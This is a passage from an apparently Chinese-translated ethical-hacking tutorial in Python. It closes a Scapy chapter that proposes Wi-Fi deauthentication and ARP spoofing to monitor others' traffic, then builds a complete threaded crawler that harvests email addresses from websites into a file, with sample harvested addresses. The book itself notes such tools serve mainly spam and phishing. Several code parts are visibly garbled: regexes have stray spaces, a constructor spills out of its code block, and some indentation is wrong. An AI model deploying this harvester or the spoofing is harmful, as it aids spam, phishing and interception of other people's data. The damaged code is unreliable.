既然你知道 DHCP 请求数据包可以提供很多有用信息，你可以使用我们之前章节创建的取消认证脚本来取消网络用户的认证，这样他们就会再次发出 DHCP 请求。因此，你将能够获取主机名和 DHCP 厂商 ID。

另一个功能是添加 MAC 厂商查询。我相信有很多 API 可以免费将 MAC 地址转换为 MAC 厂商名称；这将为每个设备及其网卡制造商提供更多信息。

在 ICMP 扫描器中，我们依赖 ICMP 回复来判断设备是否在线。如果你长时间运行程序，一些设备可能已断开连接但仍在你的列表中。因此，添加一个新列来显示 ICMP 回复的延迟时间（就像 ping 命令一样）将是一个好主意。如果延迟不再显示，那就很好地表明设备已断开连接，你可以将其从列表中省略。

还有一个小功能是，你可以使用 `colorama` 模块为设备类型着色。例如，你可以将网关（即接入点）与其他设备以及你的个人设备着色为不同的颜色（以便区分）。

一个重大且最令人兴奋的功能是，你可以对已检测到的设备执行 ARP 欺骗，从而能够监控所有通过互联网的流量。在这种情况下，你可以看到很多有用的信息，例如正在访问的网站、DNS 请求、上传或下载的数据量等等。

### 章节总结

在本章中，我们使用了 Scapy 工具来构建便于网络渗透测试的实用工具。我们从创建一个简单的网络扫描器和一个 DHCP 监听器开始。然后，我们利用网卡的监听模式执行了多种攻击，例如将 Wi-Fi 用户从其网络中踢出、伪造虚假接入点以及构建 Wi-Fi 扫描器。我们还执行了最常见的拒绝服务攻击之一，即 SYN 泛洪攻击。

之后，我们创建了用于操作本地网络内数据包的工具，例如 ARP 欺骗、DNS 欺骗、嗅探 HTTP 数据包以及向 HTTP 数据包注入代码。

最后，我们制作了一个高级网络扫描器项目，其中集成了三个主要的扫描器：ARP、ICMP 和 UDP 扫描；我们利用了 `threading` 模块来加速扫描过程，并添加了被动监听功能，以发现那些不响应扫描器的设备。

## 第 6 章：从网页中提取电子邮件地址

### 构建一个简单的电子邮件提取器

电子邮件提取器或收割器是一种软件，它从在线和离线来源提取电子邮件地址，以生成大量的地址列表。尽管这些提取器可以用于多种合法目的，例如营销活动或冷邮件营销，但不幸的是，它们主要用于发送垃圾邮件和网络钓鱼邮件。

由于网络是互联网上主要的信息来源，在本节中，你将学习如何使用 Python 构建这样一个工具，利用 `requests` 和 `requests-html` 库从网页中提取电子邮件地址。我们将在下一节中创建一个更高级的线程化电子邮件爬虫。

因为许多网站使用 JavaScript 加载数据，而不是直接渲染 HTML 代码，所以我为本节选择了 `requests-html` 库，因为它支持 JavaScript 驱动的网站。让我们安装 `requests-html` 库：

```
$ pip install requests-html
```

创建一个名为 `email_harvester.py` 的新文件，并导入以下内容：

```
import re
from requests_html import HTMLSession
```

这里我们需要 `re` 模块，因为我们将使用正则表达式从 HTML 内容中提取电子邮件。如果你不确定什么是正则表达式，它是一串定义了搜索模式的字符（详情请查看[这篇维基百科文章](https://en.wikipedia.org/wiki/Regular_expression)）。

我从 [StackOverflow 的这个回答](https://stackoverflow.com/questions/201323/how-to-validate-an-email-address-using-a-regular-expression) 中获取了最常用且最准确的电子邮件正则表达式：

```
url = "https://www.randomlists.com/email-addresses"
```

```
EMAIL_REGEX = r"""(?:[a-z0-9!#$%&'*+/=?^_`{|}~-]+(?:\.[a-z0-9!#$%&'*+/=?^_`{|}~-]+)*|"(?:[\x01-\x08\x0b\x0c\x0e-\x1f\x21\x23-\x5b\x5d-\x7f]|\\[\x01-\x09\x0b\x0c\x0e-\x7f])*")@(?:(?:[a-z0-9](?:[a-z0-9-]*[a-z0-9])?\.)+[a-z0-9](?:[a-z0-9-]*[a-z0-9])?|\[(?:(?:(2(5[0-5]|[0-4][0-9])|1[0-9][0-9]|[1-9]?[0-9]))\.){3}(?:(2(5[0-5]|[0-4][0-9])|1[0-9][0-9]|[1-9]?[0-9])|[a-z0-9-]*[a-z0-9]:(?:[\x01-\x08\x0b\x0c\x0e-\x1f\x21-\x5a\x53-\x7f]|\\[\x01-\x09\x0b\x0c\x0e-\x7f])+)\])"""
```

它很长，但这是迄今为止定义电子邮件地址通用表达方式的最佳正则表达式。

`url` 字符串是我们要从中提取电子邮件地址的 URL。我使用了一个生成随机电子邮件地址的网站（顺便说一句，它使用 JavaScript 加载数据）。

让我们启动 HTML 会话，这是一个用于 cookie 持久化和连接池的会话：

```
# 启动一个 HTTP 会话
session = HTMLSession()
```

现在让我们向该 URL 发送 GET 请求：

```
# 获取 HTTP 响应
r = session.get(url)
```

如果你确定你要提取电子邮件的网站使用 JavaScript 加载大部分数据，那么你需要执行下面这行代码：

```
# 针对 JavaScript 驱动的网站
r.html.render()
```

这将在 Chromium 中重新加载网站，并用执行了 JavaScript 的更新版本替换 HTML 内容。当然，这需要一些时间。你必须只在网站使用 JavaScript 加载数据时才执行此操作。

> 注意：首次执行 `render()` 方法时，会自动为你下载 Chromium，所以这会花费一些时间。

现在我们有了 HTML 内容和电子邮件地址正则表达式，让我们从页面中提取电子邮件：

```
for re_match in re.finditer(EMAIL_REGEX, r.html.raw_html.decode()):
    print(re_match.group())
```

`re.finditer()` 方法返回一个迭代器，遍历字符串中所有不重叠的匹配项。对于每个匹配项，迭代器返回一个匹配对象，我们使用 `group()` 方法访问匹配的字符串（即电子邮件地址）。

响应对象的最终 HTML 内容位于 `r.html.raw_html` 中。由于它是 bytes 类型，所以需要使用 `decode()` 将其转换回字符串。还有一个 `r.html.html`，它与 `raw_html` 等效但以字符串形式存在，因此不需要 `decode()`。你可以随意使用任何一个。

这是我的执行结果：

```
$ python email_harvester.py
msherr@comcast.net
miyop@yahoo.ca
ardagna@yahoo.ca
tokuhirom@att.net
atmarks@comcast.net
isotopian@live.com
hoyer@msn.com
ozawa@yahoo.com
mchugh@outlook.com
```

```
sriha@outlook.com
monopole@sbcglobal.net
```

太棒了，只需几行代码，我们就能从任何想要的网页中抓取电子邮件地址！在下一节中，我们将扩展这段代码，构建一个爬虫来提取所有网站URL，对找到的每个页面运行这段相同的代码，然后将它们保存到文本文件中。

### 构建高级电子邮件爬虫

在本节中，我们将制作一个更高级的电子邮件收集器。以下是我们将添加到程序中的一些主要功能：
- 不再从单个页面提取电子邮件，而是添加一个爬虫来访问该页面上的每个链接并解析电子邮件。
- 为防止程序无限爬取，我们添加一个整数参数，当爬取的链接数达到此参数时停止爬取。
- 我们使用线程同时运行多个电子邮件提取器，以利用互联网速度。
- 当爬虫产生待访问的链接以提取电子邮件时，其他线程将消费这些链接并访问它们以搜索电子邮件地址。

正如你可能已经注意到的，我们将构建的程序基于[生产者-消费者问题](https://en.wikipedia.org/wiki/Producer%E2%80%93consumer_problem)。如果你不确定这是什么，它是一个经典的用于多线程同步的操作系统问题。

生产者生产一些东西添加到缓冲区，消费者消费生产者制造的缓冲区中的物品。生产者和消费者必须在独立的线程上运行。

在我们的问题中，生产者是爬虫：访问给定的URL，提取所有链接，并将它们添加到缓冲区（即队列）；这些链接是电子邮件爬虫（消费者）要消费的项目。

然后爬虫会访问它在第一次爬取中找到的第二个链接，并持续爬取，直到达到一定的爬取次数。

我们将有多个消费者从该队列中读取并提取电子邮件地址，这些被称为电子邮件爬虫，并将用一个类表示。

让我们开始吧。首先，让我们安装所需的库：

```
$ pip install requests bs4 colorama
```

我们将使用BeautifulSoup来解析HTML页面中的链接，使用colorama在控制台中进行彩色打印。

打开一个名为advanced_email_spider.py的新Python文件，并导入以下内容：

```
import re, argparse, threading, time, warnings, requests, colorama
from urllib.parse import urlparse, urljoin
from queue import Queue
warnings.filterwarnings("ignore")
from bs4 import BeautifulSoup
# init the colorama module
colorama.init()
# initialize some colors
GREEN = colorama.Fore.GREEN
GRAY = colorama.Fore.LIGHTBLACK_EX
RESET = colorama.Fore.RESET
YELLOW = colorama.Fore.YELLOW
RED = colorama.Fore.RED
```

这里没什么特别的；我们导入了必要的模块并定义了将在控制台打印中使用的颜色。

接下来，我们定义程序所需的一些变量：

```
EMAIL_REGEX = r""" (?:" [ a-z0-9!#$%&'*+/=?^_`{|}~- ] + (?: \. [ a-z0-9!#$%&'*+/=?^_`{|}~- ] + ) * | " (?:" [ \x01 - \x08\x0b\x0c\x0e - \x1f\x21\x23 - \x5b\x5d - \x7f ] | \\ [ \x01 - \x09\x0b\x0c\x0e - \x0f ])) * " ) @ (?:(?:[ a-z0-9 ](?:[ a-z0-9- ] * [ a-z0-9 ]) ? \. ) + [ a-z0-9 ](?:[ a-z0-9- ] * [ a-z0-9 ]) ? | \\ (?: (?: ( 2 ( 5 [ 0-5 ] | [ 0-4 ] [ 0-9 ] ) | 1 [ 0-9 ] [ 0-9 ] | [ 1-9 ] ? [ 0-9 ] )) \. ) { 3 } (?: ( 2 ( 5 [ 0-5 ] | [ 0-4 ] [ 0-9 ] ) | 1 [ 0-9 ] [ 0-9 ] | [ 1-9 ] ? [ 0-9 ] ) | [ a-z0-9- ] * [ a-z0-9 ] ) : (?: [ \x01 - \x08\x0b\x0c\x0e - \x1f\x21 - \x5a\x53 - \x7f ] | \\ [ \x01 - \x09\x0b\x0c\x0e - \x0f ])) { 2, 12 } ) \] ) """
```

```
# EMAIL_REGEX = r"[a-zA-Z0-9.!#$%&'*+/=?^_`{|}~-]+@[a-zA-Z0-9-]+(?:\.[a-zA-Z0-9-]{2,12})*"
```

```
# forbidden TLDs, feel free to add more extensions here to prevent them identified as TLDs
FORBIDDEN_TLDS = [
    "js", "css", "jpg", "png", "svg", "webp", "gz", "zip",
    "webm", "mp3",
    "wav", "mp4", "gif", "tar", "gz", "rar", "gzip", "tgz"
]
FORBIDDEN_EXTENSIONS = [
    "js", "css", "jpg", "png", "svg", "webp", "gz", "zip", "webm", "mp3",
    "wav", "mp4", "gif", "tar", "gz", "rar", "gzip", "tgz"
]
# locks to assure mutex, one for output console & another for a file
print_lock = threading.Lock()
file_lock = threading.Lock()
```

在测试程序时，我发现许多文件被解析为电子邮件地址，因为它们的形状与电子邮件地址相同。例如，我发现许多文件被解析为电子邮件，看起来像这样：text@some-more-text.webp。正如你可能已经知道的，.webp扩展名是用于网页图像的，而不是电子邮件地址。因此，我制作了一个列表来排除这些扩展名（`FORBIDDEN_TLDS`）被解析为顶级域名（TLDs，例如.com、.net等）。在爬取时，程序还会提取不是基于文本的页面的URL，例如媒体文件的下载链接。因此，我添加了一个类似的列表并将其命名为`FORBIDDEN_EXTENSIONS`，以防止爬取这些非文本文件。由于我们的程序中有多个线程，为了确保互斥（mutex），我添加了两个锁，一个用于在控制台打印，另一个用于写入输出文件（包含结果电子邮件地址的文件）。

为了简化锁的使用，我们需要确保线程会等待其他线程完成文件写入，以防止多个线程同时访问文件并添加数据时发生数据丢失。

接下来，以下是一些用于验证URL和电子邮件地址的实用函数：

```
def is_valid_email_address(email):
    """Verify whether `email` is a valid email address
    Args:
        email (str): The target email address.
    Returns: bool"""
    for forbidden_tld in FORBIDDEN_TLDS:
        if email.endswith(forbidden_tld):
            # if the email ends with one of the forbidden TLDs, return False
            return False
    if re.search(r"\. {1} $", email):
        # if the TLD has a length of 1, definitely not an email
        return False
    elif re.search(r"\. \. * \d + . * $", email):
        # TLD contain numbers, not an email either
        return False
    # return true otherwise
    return True

def is_valid_url(url):
    """Checks whether `url` is a valid URL"""
    parsed = urlparse(url)
    return bool(parsed.netloc) and bool(parsed.scheme)

def is_text_url(url):
    """Returns False if the URL is one of the forbidden extensions. True otherwise"""
    for extension in FORBIDDEN_EXTENSIONS:
        if url.endswith(extension):
            return False
    return True
```

尽管我们正在使用一个相对较好的正则表达式来提取电子邮件，但我添加了第二层验证来验证电子邮件地址，并防止我之前提到的文件被解析为电子邮件地址。此外，一些虚假地址的顶级域名（TLD）包含数字，一些只包含一个字符；此函数将过滤掉这些地址。

`is_valid_url()`函数检查URL是否有效；这在爬虫中很有用。而`is_text_url()`检查URL是否包含基于文本的内容，例如原始文本、HTML等，这有助于从要访问的URL中排除基于媒体的URL。

接下来，让我们开始编写爬虫：

```
class Crawler(threading.Thread):
    def __init__(self, first_url, delay, crawl_external_urls=False, max_crawl_urls=30):
        # Call the Thread class's init function
        super().__init__()
        self.first_url = first_url
        self.delay = delay
        # whether to crawl external urls than the domain specified in the first url
        self.crawl_external_urls = crawl_external_urls
        self.max_crawl_urls = max_crawl_urls
        # a dictionary that stores visited urls along with their HTML content
        self.visited_urls = {}
        # domain name of the base URL without the protocol
        self.domain_name = urlparse(self.first_url).netloc
```

## 简单调试信息，用于查看域名是否成功提取

# print("Domain name:", self.domain_name)

# 初始化链接集合（唯一链接）

self.internal_urls = set()

self.external_urls = set()

# 初始化将由邮件爬虫读取的队列

self.urls_queue = Queue()

# 将第一个URL添加到队列

self.urls_queue.put(self.first_url)

# 一个计数器，表示已访问的URL总数

# 用于在达到 `self.max_crawl_urls` 时停止爬取

self.total_urls_visited = 0

由于爬虫将在单独的线程中运行，我将其设计为基于类的线程，这意味着继承自 threading 模块的 Thread 类，并重写 run() 方法。在爬虫构造函数中，我们定义了一些有价值的属性：

爬虫将访问的第一个URL（稍后将从命令行参数传递）。

（以秒为单位）有助于避免过载Web服务器并防止IP封锁。

是否爬取外部URL（相对于第一个URL）。

最大爬取次数。

我们还初始化了方便的对象属性：

一个字典，帮助我们存储爬虫访问过的URL及其HTML响应；它将对邮件爬虫很有用，可以防止多次请求同一页面。

第一个访问的URL的域名，有助于确定提取的链接是外部链接还是内部链接。

分别用于内部和外部链接的集合。

这是生产者-消费者缓冲区，来自内置Python的队列。爬虫将URL添加到此队列中，邮件蜘蛛将消费它们（访问它们并提取电子邮件地址）。

这是一个计数器，表示爬虫访问的URL总数。它用于在达到最大爬取次数时停止爬取。接下来，让我们创建一个方法，给定一个URL，提取所有

内部或外部链接，将它们添加到上述集合和队列中，并返回它们：

```python
def get_all_website_links(self, url):
    """返回在 `url` 上找到的所有属于同一网站的URL"""
    # `url` 的所有URL
    urls = set()
    # 发起HTTP请求
    res = requests.get(url, verify=False, timeout=10)
    # 构建soup以解析HTML
    soup = BeautifulSoup(res.text, "html.parser")
    # 存储访问过的URL及其HTML
    self.visited_urls[url] = res.text
    for a_tag in soup.findAll("a"):
        href = a_tag.attrs.get("href")
        if href == "" or href is None:
            # href为空标签
            continue
        # 如果是相对链接（非绝对链接），则连接URL
        href = urljoin(url, href)
        parsed_href = urlparse(href)
        # 移除URL GET参数、URL片段等
        href = parsed_href.scheme + "://" + parsed_href.netloc + parsed_href.path
        if not is_valid_url(href):
            # 不是有效的URL
            continue
        if href in self.internal_urls:
            # 已在集合中
            continue
        if self.domain_name not in href:
            # 外部链接
            if href not in self.external_urls:
                # 调试信息，用于在发现外部链接时查看
                # print(f"{GRAY}[!] External link: {href}{RESET}")
                # 外部链接，添加到外部URL集合
                self.external_urls.add(href)
                if self.crawl_external_urls:
                    # 如果允许提取外部链接的电子邮件，
                    # 将它们放入队列
                    self.urls_queue.put(href)
                continue
        # 调试信息，用于在发现内部链接时查看
        # print(f'{GREEN}[*] Internal link: {href}{RESET}')
        # 将新URL添加到urls、队列和内部URL集合
        urls.add(href)
        self.urls_queue.put(href)
        self.internal_urls.add(href)
    return urls
```

这是爬虫将用于从URL中提取链接的主要方法。请注意，在发出请求后，我们将目标URL的响应HTML存储在 visited_urls 对象属性中；然后我们将提取的链接添加到队列和其他集合中。你可以查看这个在线教程以获取有关此函数的更多信息。接下来，我们创建 crawl() 方法：

```python
def crawl(self, url):
    """爬取网页并提取所有链接。
    你可以在 `self.external_urls` 和
    `self.internal_urls` 属性中找到所有链接。"""
    # 如果URL不是文本文件，即不是HTML、PDF、文本等，
    # 那么直接返回并不爬取，因为这是不必要的下载
    if not is_text_url(url):
        return
    # 增加已访问URL的数量
    self.total_urls_visited += 1
    with print_lock:
        print(f"{YELLOW} [*] Crawling: {url}{RESET} ")
    # 从URL中提取所有链接
    links = self.get_all_website_links(url)
    for link in links:
        # 如果 max_crawl_urls 尚未达到，则爬取每个提取的链接
        if self.total_urls_visited > self.max_crawl_urls:
            break
        self.crawl(link)
    # 简单的延迟，以避免过载服务器并导致其封锁我们的IP
    time.sleep(self.delay)
```

首先，我们检查它是否是文本URL。如果不是，我们直接返回并不爬取该页面，因为它是不可读的且不会包含链接。

其次，我们使用 get_all_website_links() 方法获取所有链接，然后对每个链接递归调用 crawl() 方法，直到达到 max_crawl_urls。

接下来，让我们创建 run() 方法，它简单地调用 crawl()：

```python
def run(self):
    # 运行的线程将开始爬取传递的第一个URL
    self.crawl(self.first_url)
```

太好了，现在我们完成了生产者，让我们深入了解 EmailSpider 类（即消费者）：

```python
class EmailSpider:
    def __init__(self, crawler: Crawler, n_threads=20, output_file="extracted-emails.txt"):
        self.crawler = crawler
        # 包含提取的URL的集合
        self.extracted_emails = set()
        # 线程数
        self.n_threads = n_threads
        self.output_file = output_file
```

EmailSpider 类将运行多个线程；因此，我们将爬虫和要生成的线程数传递给它。我们还创建了包含提取的电子邮件地址的 extracted_emails 集合。接下来，让我们创建接受URL作为参数并返回提取的电子邮件列表的方法：

```python
def get_emails_from_url(self, url):
    # 如果URL以我们不感兴趣的扩展名结尾，
    # 返回空集合
    if not is_text_url(url):
        return set()
    # 如果URL未被爬虫访问，则获取HTTP响应
    if url not in self.crawler.visited_urls:
        try:
            with print_lock:
                print(f"{YELLOW}[*] Getting Emails from {url}{RESET}")
            r = requests.get(url, verify=False, timeout=10)
        except Exception as e:
            with print_lock:
                print(e)
            return set()
        else:
            text = r.text
    else:
        # 如果URL已被爬虫访问，
        # 则直接获取响应HTML，无需再次请求
        text = self.crawler.visited_urls[url]
    emails = set()
    try:
        # 我们使用 finditer() 来查找多个电子邮件地址（如果可用）
        for re_match in re.finditer(EMAIL_REGEX, text):
            email = re_match.group()
            # 如果是有效的电子邮件地址，则将其添加到我们的集合中
            if is_valid_email_address(email):
                emails.add(email)
    except Exception as e:
        with print_lock:
            print(e)
        return set()
    # 返回电子邮件集合
    return emails
```

上述函数的核心实际上是我们之前做的简单版本的电子邮件提取器的代码。我们添加了一个条件来检查爬虫是否已经访问过该URL。如果是，我们只需检索HTML响应并继续提取页面上的电子邮件地址。如果爬虫没有访问该URL，我们再次发起HTTP请求，超时时间为10秒，并将 verify 设置为 False 以不验证SSL，因为这需要时间。你可以根据你的偏好和网络条件随意编辑超时时间。在使用正则表达式解析电子邮件后，我们使用先前定义的 is_valid_email_address() 函数进行双重检查，以防止一些误报。

### 运行代码

在程序测试过程中，我遇到过一些积极的发现。接下来，我们创建一个包装方法，该方法从爬虫对象的队列中获取URL，使用上述方法提取电子邮件，然后将它们写入传递给`EmailSpider`类构造函数的输出文件中：

```python
def scan_urls(self):
    while True:
        # get the URL from the URLs queue
        url = self.crawler.urls_queue.get()
        # extract the emails from the response HTML
        emails = self.get_emails_from_url(url)
        for email in emails:
            with print_lock:
                print("[+] Got email:", email, "from url:", url)
            if email not in self.extracted_emails:
                # if the email extracted is not in the extracted emails set
                # add it to the set and print to the output file as well
                with file_lock:
                    with open(self.output_file, "a") as f:
                        print(email, file=f)
                self.extracted_emails.add(email)
            # task done for that queue item
            self.crawler.urls_queue.task_done()
```

注意它是在一个无限`while`循环中。不用担心，因为它会在一个单独的守护线程中运行，这意味着该线程将在主线程退出后停止运行。

让我们为这个类创建`run()`方法，该方法生成调用`scan_urls()`方法的线程：

```python
def run(self):
    for t in range(self.n_threads):
        # spawn self.n_threads to run self.scan_urls
        t = threading.Thread(target=self.scan_urls)
        # daemon thread
        t.daemon = True
        t.start()
    # wait for the queue to empty
    self.crawler.urls_queue.join()
    print(f"[+] A total of {len(self.extracted_emails)} emails were extracted & saved.")
```

我们根据传递给该对象的指定线程数来生成线程；这些是守护线程，意味着它们将在主线程完成后停止运行。

这个`run()`方法将在主线程上运行。生成线程后，我们等待队列清空，以便主线程可以结束；因此，守护线程将停止运行，程序将关闭。

接下来，我添加了一个简单的统计跟踪器（它也是一个守护线程），每五秒打印一些关于爬虫和当前活动线程的统计信息：

```python
def track_stats(crawler: Crawler):
    # print some stats about the crawler & active threads every 5 seconds,
    # feel free to adjust this on your own needs
    while is_running:
        with print_lock:
            print(f"{RED}[+] Queue size: {crawler.urls_queue.qsize()}{RESET}")
            print(f"{GRAY}[+] Total Extracted External links: {len(crawler.external_urls)}{RESET}")
            print(f"{GREEN}[+] Total Extracted Internal links: {len(crawler.internal_urls)}{RESET}")
            print(f"[*] Total threads running: {threading.active_count()}")
        time.sleep(5)

def start_stats_tracker(crawler: Crawler):
    # wrapping function to spawn the above function in a separate daemon thread
    t = threading.Thread(target=track_stats, args=(crawler,))
    t.daemon = True
    t.start()
```

最后，让我们使用`argparse`模块来解析命令行参数，并将它们相应地传递给我们构建的类：

```python
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Advanced Email Spider")
    parser.add_argument("url", help="URL to start crawling from & extracting email addresses")
    parser.add_argument("-m", "--max-crawl-urls",
                        help="The maximum number of URLs to crawl, default is 30.",
                        type=int, default=30)
    parser.add_argument("-t", "--num-threads",
                        help="The number of threads that runs extracting emails from individual pages. Default is 10",
                        type=int, default=10)
    parser.add_argument("--crawl-external-urls",
                        help="Whether to crawl external URLs that the domain specified",
                        action="store_true")
    parser.add_argument("--crawl-delay",
                        help="The crawl delay in seconds, useful for not overloading web servers",
                        type=float, default=0.01)
    # parse the command-line arguments
    args = parser.parse_args()
    url = args.url
    # set the global variable indicating whether the program is still running
    # helpful for the tracker to stop running whenever the main thread stops
    is_running = True
    # initialize the crawler and start crawling right away
    crawler = Crawler(url, max_crawl_urls=args.max_crawl_urls, delay=args.crawl_delay,
                      crawl_external_urls=args.crawl_external_urls)
    crawler.start()
    # give the crawler some time to fill the queue
    time.sleep(5)
    # start the statistics tracker, print some stats every 5 seconds
    start_stats_tracker(crawler)
    # start the email spider that reads from the crawler's URLs queue
    email_spider = EmailSpider(crawler, n_threads=args.num_threads)
    email_spider.run()
    # set the global variable so the tracker stops running
    is_running = False
```

命令行传递了五个主要参数，前面已经解释过。我们通过初始化爬虫并启动爬虫线程来开始程序。之后，我们给它一些时间来生成链接（睡眠五秒似乎是一个简单的解决方案）到队列中。然后，我们启动跟踪器和电子邮件提取器。在电子邮件提取器的`run()`方法返回后，我们将`is_running`设置为`False`，这样跟踪器就会退出循环。

我尝试在多个地方使用不同参数运行该程序。以下是其中一个示例：

```
$ python advanced_email_spider.py https://en.wikipedia.org/wiki/Python_(programming_language) -m 10 -t 20 --crawl-external-urls --crawl-delay 0.1
```

我指示爬虫从维基百科上定义Python编程语言的页面开始，只爬取十个页面，生成20个消费者线程，每次爬取延迟0.1秒，并允许爬取维基百科之外的外部URL。以下是输出结果：

![](img/34289ac1ca48c20ab28889d99565e5a4_558_0.png)

该程序会打印几乎所有内容：已爬取的URL、提取的电子邮件以及爬虫用于获取电子邮件的目标URL。跟踪器还每5秒打印一次你看到的这些有价值的彩色信息。

运行10分钟后，令人惊讶的是，该程序从超过4700个URL中提取了414个电子邮件地址，其中大部分是不应包含任何电子邮件地址的维基百科页面。

请注意，爬虫可能会在同一个域名下产生大量链接，这意味着爬虫将使该服务器过载，因此可能会封锁你的IP地址。

有许多方法可以防止这种情况；最简单的是在爬虫上减少线程数量，例如五个，或者在爬虫上添加延迟（因为当前的延迟仅适用于爬虫）。此外，如果传递给程序的第一个URL响应缓慢，你可能无法成功爬取它，因为当前程序在生成电子邮件收集器线程之前会休眠5秒。如果消费者在队列中找不到任何链接，它们将简单退出；因此，你将无法提取任何内容。因此，当服务器响应慢时，你可以增加休眠的秒数。

另一个问题是，其他扩展名不是基于文本的，也不在`FORBIDDEN_EXTENSIONS`列表中。爬虫会下载它们，这可能会减慢你的程序速度并下载不必要的文件。

我曾遇到程序挂起几分钟（甚至几小时，取决于你的互联网连接速度）的情况，下载了一个1GB以上的文件，结果发现是爬虫在某处提取的一个ZIP文件。在我经历那次之后，我决定将该扩展名添加到列表中。因此，我建议你向此列表添加更多扩展名，使程序在这种情况下更加健壮。

就是这样！你现在已成功从零开始使用Python构建了一个电子邮件爬虫！如果你从这个程序中学到了一些东西，那么你肯定正走在实现目标的良好道路上！

### 结论

在本章中，我们首先创建了一个简单的邮件提取器。接着，我们在脚本中添加了更复杂的代码，使其能够使用Python线程爬取网站并提取电子邮件地址。恭喜！你已经完成了最后一章，希望也完成了整本书的学习！你随时可以通过这个链接或此GitHub仓库访问整本书的文件。在本书中，我们涵盖了使用Python进行道德黑客的各类主题，从信息收集脚本到构建键盘记录器、反向shell等恶意软件。之后，我们制作了离线和在线密码破解工具。随后，我们了解了如何通过从文件、密码以及Chrome浏览器中提取有价值的元数据（甚至包括隐藏图片中的秘密数据）来执行数字取证调查。紧接着，我们探索了Scapy库的功能，并基于它构建了多种工具。最后，我们构建了一个高级邮件爬虫，可以爬取网页并查找电子邮件地址。在完成本书的学习后，我建议你修改代码以适应自己的需求。例如，你可以利用本书中介绍的一些实用函数和脚本，构建更高级的程序，实现你想要自动化的任务。